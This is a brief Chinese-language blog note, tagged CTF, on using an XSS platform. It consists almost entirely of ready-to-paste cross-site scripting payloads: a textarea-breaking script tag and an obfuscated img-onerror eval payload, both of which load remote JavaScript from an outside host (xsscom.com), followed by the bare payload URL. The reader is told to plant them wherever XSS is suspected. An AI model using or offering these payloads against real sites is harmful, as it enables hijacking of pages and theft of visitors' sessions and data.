---
title: XSSplatform
date: 2021-12-05 10:57:50
tags: [Web,XSS]
categories: CTF
---
将如下代码植入怀疑出现xss的地方（注意'的转义），即可在 项目内容 观看XSS效果

`</textarea>'"><script src=http://xsscom.com//a0zR72></script>`

或者

`</textarea>'"><img src=# id=xssyou style=display:none onerror=eval(unescape(/var%20b%3Ddocument.createElement%28%22script%22%29%3Bb.src%3D%22http%3A%2F%2Fxsscom.com%2F%2Fa0zR72%22%3B%28document.getElementsByTagName%28%22HEAD%22%29%5B0%5D%7C%7Cdocument.body%29.appendChild%28b%29%3B/.source));//>`

再或者以你任何想要的方式插入

`http://xsscom.com//a0zR72`

再或者以你任何想要的方式插入

`<script src=></script>`